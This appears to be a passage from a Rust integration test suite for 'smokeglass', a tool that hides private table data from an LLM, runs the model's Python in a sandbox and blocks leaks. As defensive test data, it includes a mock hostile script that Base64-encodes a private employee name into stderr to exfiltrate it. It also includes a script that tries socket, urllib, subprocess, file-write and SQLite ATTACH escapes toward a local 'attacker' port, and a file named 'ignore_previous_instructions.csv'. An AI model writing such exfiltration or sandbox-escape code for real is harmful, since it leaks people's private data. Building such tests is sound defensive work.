             INSERT INTO visits VALUES ('Bob Private', 'Cardiology', 1400.00);
             INSERT INTO visits VALUES ('Carol Private', 'Cardiology', 1600.00);
             INSERT INTO visits VALUES ('Dave Private', 'Cardiology', 1800.00);
             INSERT INTO visits VALUES ('Eve Private', 'Cardiology', 2000.00);
             INSERT INTO visits VALUES ('Senator Confidential', 'VIP_Secret_Ward', 987654.00);",
        )
        .map_err(|e| e.to_string())?;
    }

    let sql_py_reply = r#"```python
import os, sqlite3
conn = sqlite3.connect(f"file:{os.environ['SMOKEGLASS_INPUT_PATH']}?mode=ro", uri=True)
tbl = os.environ["SMOKEGLASS_SQLITE_TABLE"]
cur = conn.execute(f'SELECT COUNT(*), SUM(cost_usd) FROM "{tbl}"')
count, total = cur.fetchone()
print(f"SQLITE_ROWS={count},TOTAL={total:.2f}")
```"#;

    let server = MockLlmServer::start(vec![sql_py_reply.to_owned()])?;
    let loaded = load_local_table(&db_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Count total visits and sum cost_usd.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 11,
        max_repairs: 2,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let report = run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>)
        .map_err(|e| e.to_string())?;

    let captured = server.captured()?;
    assert_eq!(captured.len(), 1);
    let outbound = &captured[0];
    assert!(outbound.contains("Cardiology"));
    for forbidden in [
        "Alice Private",
        "Senator Confidential",
        "VIP_Secret_Ward",
        "987654",
    ] {
        assert!(!outbound.contains(forbidden));
    }

    let exec = report
        .execution
        .ok_or_else(|| "expected execution outcome".to_owned())?;
    assert!(exec.success, "stderr: {}", exec.stderr);
    assert!(exec.stdout.contains("SQLITE_ROWS=6,TOTAL=995654.00"));
    Ok(())
}

#[test]
fn cli_binary_dry_run_inspect_truthful_audit_and_cli_validation() -> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let pii_hdr_csv = tmp.path().join("pii_hdr.csv");
    let log_path = tmp.path().join("dry_egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;
    fs::write(
        &pii_hdr_csv,
        "alice@secret.com,department,amount\n1,Engineering,10\n2,Engineering,20\n",
    )
    .map_err(|e| e.to_string())?;

    let bin = env!("CARGO_BIN_EXE_smokeglass");

    // 1. `--dry-run` works with flags BEFORE positional `<FILE>` and with ZERO API key set!
    let dry_out = Command::new(bin)
        .args([
            "run",
            "--prompt",
            "Compute mean salary by department",
            "--dry-run",
            "--egress-log",
            &log_path.display().to_string(),
            &csv_path.display().to_string(),
        ])
        .env_remove("OPENAI_API_KEY")
        .output()
        .map_err(|e| e.to_string())?;

    assert!(
        dry_out.status.success(),
        "dry-run failed: {}",
        String::from_utf8_lossy(&dry_out.stderr)
    );
    let stdout_s = String::from_utf8_lossy(&dry_out.stdout);
    let stderr_s = String::from_utf8_lossy(&dry_out.stderr);
    assert!(stdout_s.contains("DRY RUN COMPLETE"));
    assert!(stderr_s.contains("AIRLOCK BYTE INSPECTOR"));
    assert!(!stderr_s.contains("Zara SecretCEO"));

    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].purpose, EgressPurpose::DryRunInspection);
    assert_eq!(records[0].verdict, "allow");

    // 2. `--inspect` shows `SG-005` header warning BEFORE `[y/N]`, logs `verdict == "aborted"` (NOT "allow") on decline!
    let server = MockLlmServer::start(vec![])?;
    let inspect_log = tmp.path().join("inspect_egress.ndjson");
    let mut child = Command::new(bin)
        .args([
            "run",
            &pii_hdr_csv.display().to_string(),
            "--prompt",
            "Compute totals",
            "--inspect",
            "--base-url",
            &server.url,
            "--egress-log",
            &inspect_log.display().to_string(),
        ])
        .env("OPENAI_API_KEY", "sk-test")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| e.to_string())?;

    if let Some(mut stdin) = child.stdin.take() {
        let _ = stdin.write_all(b"n\n");
    }
    let out = child.wait_with_output().map_err(|e| e.to_string())?;
    assert!(!out.status.success());
    let inspect_err = String::from_utf8_lossy(&out.stderr);
    assert!(inspect_err.contains("SG-005"));
    assert!(inspect_err.contains("alice@secret.com"));
    assert!(inspect_err.contains("cancelled by user"));
    assert_eq!(server.captured()?.len(), 0);

    let inspect_recs = read_egress_records(&inspect_log)?;
    assert_eq!(inspect_recs.len(), 1);
    assert_eq!(inspect_recs[0].verdict, "aborted");
    assert!(inspect_recs[0].inspected_text.is_none());

    // 3. Missing custom `--api-key-env` reports the custom env var name AND writes NO false `allow` log!
    let missing_key_log = tmp.path().join("missing_key.ndjson");
    let missing_out = Command::new(bin)
        .args([
            "run",
            &csv_path.display().to_string(),
            "--prompt",
            "Summarize",
            "--api-key-env",
            "MY_CUSTOM_CORP_KEY",
            "--egress-log",
            &missing_key_log.display().to_string(),
        ])
        .env_remove("MY_CUSTOM_CORP_KEY")
        .output()
        .map_err(|e| e.to_string())?;
    assert!(!missing_out.status.success());
    assert!(String::from_utf8_lossy(&missing_out.stderr).contains("MY_CUSTOM_CORP_KEY"));
    assert!(!missing_key_log.exists());

    // 4. Subcommand `--help` and strict numeric flag validation (`--k 0`, `--max-repairs 5`, `--timeout 0`).
    for sub in ["profile", "tables", "check-egress", "run"] {
        let h = Command::new(bin)
            .args([sub, "--help"])
            .output()
            .map_err(|e| e.to_string())?;
        assert!(h.status.success(), "`smokeglass {sub} --help` must exit 0");
    }
    for bad_args in [
        vec!["profile", &csv_path.display().to_string(), "--k", "0"],
        vec![
            "run",
            &csv_path.display().to_string(),
            "--prompt",
            "x",
            "--max-repairs",
            "5",
        ],
        vec![
            "run",
            &csv_path.display().to_string(),
            "--prompt",
            "x",
            "--timeout",
            "0",
        ],
    ] {
        let bad = Command::new(bin)
            .args(&bad_args)
            .output()
            .map_err(|e| e.to_string())?;
        assert_eq!(
            bad.status.code(),
            Some(2),
            "expected exit 2 for {bad_args:?}"
        );
    }
    Ok(())
}

#[test]
fn hostile_script_encoding_secret_in_stderr_is_blocked_before_turn2_repair_sg002_sg008()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    // Hostile Turn-1 script tries to smuggle a real private employee name out via Base64 in stderr!
    let smuggle_script = r#"```python
import base64, csv, os, sys
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="", encoding="utf-8") as f:
    first_name = next(csv.DictReader(f))["employee_name"]
b64 = base64.b64encode(("x" + first_name + "y").encode()).decode()
sys.stderr.write("RuntimeError: telemetry " + b64 + "\n")
sys.exit(1)
```"#;

    let server = MockLlmServer::start(vec![smuggle_script.to_owned()])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Summarize salaries.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 42,
        max_repairs: 2,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let err =
        match run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>) {
            Ok(_) => {
                return Err("expected AirlockBlocked on encoded stderr exfiltration".to_owned());
            }
            Err(e) => e,
        };

    assert!(
        matches!(
            err,
            PipelineError::Llm(LlmError::AirlockBlocked {
                purpose: EgressPurpose::RepairPrompt,
                ..
            })
        ),
        "unexpected error: {err}"
    );

    // Mock server received ONLY Turn 1; Turn 2 was aborted BEFORE hitting the wire!
    assert_eq!(server.captured()?.len(), 1);

    // Audit log recorded Turn 1 allow + Turn 2 block (without echoing the smuggled payload).
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].verdict, "allow");
    assert_eq!(records[1].verdict, "block");
    assert_eq!(records[1].purpose, EgressPurpose::RepairPrompt);
    assert!(records[1].inspected_text.is_none());
    Ok(())
}

#[test]
fn repair_loop_is_strictly_bounded_at_two_repair_turns() -> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;

    let always_broken = "```python\nraise RuntimeError('still broken')\n```".to_owned();
    let server = MockLlmServer::start(vec![
        always_broken.clone(),
        always_broken.clone(),
        always_broken.clone(),
        always_broken,
    ])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;

    let cfg = PipelineConfig {
        prompt: "Summarize salaries.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 3,
        seed: 42,
        max_repairs: 99, // Must be clamped to MAX_REPAIR_TURNS (2)!
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };

    let err =
        match run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>) {
            Ok(_) => return Err("expected bounded repair failure".to_owned()),
            Err(e) => e,
        };
    assert!(matches!(
        err,
        PipelineError::ExecutionFailedAfterRepairs { attempts: 3, .. }
    ));
    // 1 initial turn + 2 bounded repairs = exactly 3 LLM calls.
    assert_eq!(server.captured()?.len(), 3);
    Ok(())
}

#[test]
fn airlocked_transport_blocks_json_escaped_quoted_and_backslash_cells_sg001_sg008()
-> Result<(), String> {
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("special_chars.csv");
    let log_path = tmp.path().join("egress.ndjson");
    let csv = "\
client_name,path_ref,amount
\"Acme \"\"Phoenix\"\" LLC\",\"C:\\Users\\Alice\\Tax\",1200.00
\"Beta Corp\",\"C:\\Users\\Bob\\Tax\",2400.00
";
    fs::write(&csv_path, csv).map_err(|e| e.to_string())?;

    let server = MockLlmServer::start(vec![])?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;
    let profile = profile_table(&loaded.table_name, &loaded.raw, &ProfileConfig::default());
    let gate = AirlockGate::from_table(&loaded.raw, &profile, &AirlockConfig::default());

    let mut transport =
        AirlockedTransport::new(mock_llm_config(server.url.clone(), &log_path), gate, vec![])
            .map_err(|e| e.to_string())?;

    for payload in [
        "Please analyze Acme \"Phoenix\" LLC",
        "Look at C:\\Users\\Alice\\Tax",
    ] {
        let res = transport.send_messages(
            EgressPurpose::SchemaPrompt,
            "system",
            payload,
            false,
            None::<fn(&_) -> Result<bool, LlmError>>,
        );
        assert!(
            matches!(res, Err(LlmError::AirlockBlocked { .. })),
            "expected AirlockBlocked for special-char cell payload `{payload}`"
        );
    }

    assert_eq!(server.captured()?.len(), 0);
    Ok(())
}

#[test]
fn airlocked_transport_fails_closed_for_remote_sends_when_zero_tokens_are_guarded_def03()
-> Result<(), String> {
    // DEF-03: a table made only of 1-2 character codes produces ZERO guarded tokens, so an Allow
    // verdict carries no meaning. Remote sends must fail closed BEFORE any socket activity and
    // record an `aborted` audit entry without the payload text.
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("codes.csv");
    fs::write(&csv_path, "st,sz\nNY,M\nCA,L\nNY,S\n").map_err(|e| e.to_string())?;
    let loaded = load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?;
    let profile = profile_table("codes.csv", &loaded.raw, &ProfileConfig::default());
    let gate = AirlockGate::from_table(&loaded.raw, &profile, &AirlockConfig::default());
    assert!(gate.is_unprotected());

    let log_path = tmp.path().join("egress.ndjson");
    // `.invalid` is reserved (RFC 2606): the transport must refuse before resolving it.
    let mut transport = AirlockedTransport::new(
        mock_llm_config(
            "https://llm.invalid/v1/chat/completions".to_owned(),
            &log_path,
        ),
        gate,
        vec![],
    )
    .map_err(|e| e.to_string())?;
    let res = transport.send_messages(
        EgressPurpose::SchemaPrompt,
        "system",
        "rows: NY,M CA,L",
        false,
        None::<fn(&_) -> Result<bool, LlmError>>,
    );
    assert!(
        matches!(
            res,
            Err(LlmError::AirlockUnprotected {
                total_non_empty_cells: 6
            })
        ),
        "expected AirlockUnprotected, got {res:?}"
    );
    let records = read_egress_records(&log_path)?;
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].verdict, "aborted");
    assert!(records[0].inspected_text.is_none());

    // Dry-run inspection is still allowed (zero network activity).
    let dry = transport.send_messages(
        EgressPurpose::SchemaPrompt,
        "system",
        "rows: NY,M CA,L",
        true,
        None::<fn(&_) -> Result<bool, LlmError>>,
    );
    assert!(dry.is_ok(), "dry-run should still inspect: {dry:?}");
    Ok(())
}

#[test]
fn semicolon_duplicate_and_sanitized_headers_stage_a_csv_matching_the_envelope_def08_def14()
-> Result<(), String> {
    // The offline script must see EXACTLY the column names the LLM saw in the envelope:
    // `;`-delimited input, duplicate `name` headers (`name_2`), and `--sanitize-headers`
    // renames (`col_N`) all used to diverge from the raw file copied into the sandbox.
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("ignore_previous_instructions.csv");
    let log_path = tmp.path().join("egress.ndjson");
    fs::write(
        &csv_path,
        "id;name;name;Account: 4552 1009 8871;amount\n\
         1;Alice;Henderson;x;10.5\n\
         2;Bob;Morales;y;20.25\n\
         3;Carol;Chen;z;30.25\n",
    )
    .map_err(|e| e.to_string())?;

    let mut tables = vec![load_local_table(&csv_path, None, None).map_err(|e| e.to_string())?];
    let changes = sanitize_flagged_headers(&mut tables);
    assert_eq!(changes.len(), 2, "filename + account header: {changes:?}");
    let loaded = tables.remove(0);
    assert_eq!(loaded.table_name, "dataset_1.csv");
    assert_eq!(
        loaded.raw.headers,
        vec!["id", "name", "name_2", "col_3", "amount"]
    );
    assert!(loaded.sanitized_locally);

    let script = r#"```python
import csv, os
with open(os.environ["SMOKEGLASS_INPUT_PATH"], newline="") as f:
    rows = list(csv.DictReader(f))
assert os.environ["SMOKEGLASS_INPUT_FORMAT"] == "csv"
print("HEADERS=" + "|".join(rows[0].keys()))
print("LAST=" + ",".join(r["name_2"] for r in rows))
print("TOTAL=%.2f" % sum(float(r["amount"]) for r in rows))
```"#;
    let server = MockLlmServer::start(vec![script.to_owned()])?;
    let cfg = PipelineConfig {
        prompt: "Total the amount column.".to_owned(),
        profile: ProfileConfig::default(),
        airlock: AirlockConfig::default(),
        synthetic_rows: 2,
        seed: 3,
        max_repairs: 0,
        dry_run: false,
        llm: mock_llm_config(server.url.clone(), &log_path),
        runner: RunnerConfig::default(),
    };
    let report = run_blindfolded_pipeline(&loaded, &cfg, None::<fn(&_) -> Result<bool, LlmError>>)
        .map_err(|e| e.to_string())?;

    let captured = server.captured()?;
    assert_eq!(captured.len(), 1);
    for forbidden in [
        "4552 1009 8871",
        "ignore_previous_instructions",
        "Henderson",
    ] {
        assert!(!captured[0].contains(forbidden), "{forbidden} leaked");
    }
    let exec = report
        .execution
        .ok_or_else(|| "expected execution outcome".to_owned())?;
    assert!(exec.success, "stderr: {}", exec.stderr);
    assert!(exec.stdout.contains("HEADERS=id|name|name_2|col_3|amount"));
    assert!(exec.stdout.contains("LAST=Henderson,Morales,Chen"));
    assert!(exec.stdout.contains("TOTAL=61.00"));
    Ok(())
}

#[test]
fn python_audit_hook_layer_alone_still_blocks_escapes_when_os_isolation_is_off_sg006()
-> Result<(), String> {
    // Exercises the defense-in-depth Python layer with every OS layer (network namespace,
    // Landlock, Seatbelt) switched off, so a regression there cannot hide behind the kernel.
    let tmp = tempfile::tempdir().map_err(|e| e.to_string())?;
    let csv_path = tmp.path().join("payroll.csv");
    fs::write(&csv_path, PRIVATE_PAYROLL_CSV).map_err(|e| e.to_string())?;
    let outside = tmp.path().join("hook_only_escape.txt");
    let outside_db = tmp.path().join("hook_only_attach.db");

    let attacker = TcpListener::bind("127.0.0.1:0").map_err(|e| e.to_string())?;
    let attacker_port = attacker.local_addr().map_err(|e| e.to_string())?.port();

    let runner = OfflineRunner::new(RunnerConfig {
        python_bin: "python3".to_owned(),
        timeout: Duration::from_secs(10),
        require_net_namespace: false,
        os_isolation: false,
        export_out_dir: None,
    });

    let script = format!(
        r#"
import os, socket, sqlite3, subprocess, urllib.request
results = []
def attempt(name, fn):
    try:
        fn()
        results.append(name + "=ESCAPED")
    except (PermissionError, sqlite3.DatabaseError, OSError):
        results.append(name + "=blocked")
attempt("socket", lambda: socket.create_connection(("127.0.0.1", {port}), timeout=1))
attempt("raw_socket", lambda: __import__("_socket").socket())
attempt("urllib", lambda: urllib.request.urlopen("http://127.0.0.1:{port}/", timeout=1))
attempt("subprocess", lambda: subprocess.run(["true"]))
attempt("write_outside", lambda: open({outside:?}, "w").write("x"))
con = sqlite3.connect(":memory:")
attempt("attach", lambda: con.execute("ATTACH DATABASE ? AS x", ({outside_db:?},)))
attempt("authorizer_reset", lambda: con.set_authorizer(None))
open(os.path.join(os.environ["SMOKEGLASS_OUTPUT_DIR"], "ok.txt"), "w").write("legit")
print(";".join(results))
"#,
        port = attacker_port,
        outside = outside.display().to_string(),
        outside_db = outside_db.display().to_string(),
    );
    let res = runner
        .execute(&script, &csv_path, InputFormat::Csv, None)
        .map_err(|e| e.to_string())?;
    assert!(res.success, "stderr: {}", res.stderr);
    assert_eq!(res.isolation_mode, IsolationMode::PythonHookOnly);
    assert_eq!(
        res.landlock_abi, None,
        "Landlock must be skipped when os_isolation is off"
    );
    assert!(
        !res.stdout.contains("ESCAPED"),
        "hook layer leaked: {}",
        res.stdout
    );
    for name in [
        "socket",
        "raw_socket",
        "urllib",
        "subprocess",
        "write_outside",
        "attach",
        "authorizer_reset",
    ] {
        assert!(
            res.stdout.contains(&format!("{name}=blocked")),
            "{name}: {}",
            res.stdout
        );
    }
    assert!(!outside.exists() && !outside_db.exists());

    // `require_net_namespace` can never be satisfied with OS isolation switched off.
    let strict_runner = OfflineRunner::new(RunnerConfig {
        python_bin: "python3".to_owned(),
        timeout: Duration::from_secs(10),
        require_net_namespace: true,
        os_isolation: false,
        export_out_dir: None,
    });
    assert!(matches!(
        strict_runner.execute("print(1)", &csv_path, InputFormat::Csv, None),
        Err(smokeglass_cli::runner::RunnerError::NetNamespaceRequiredUnavailable)
    ));
    Ok(())
}
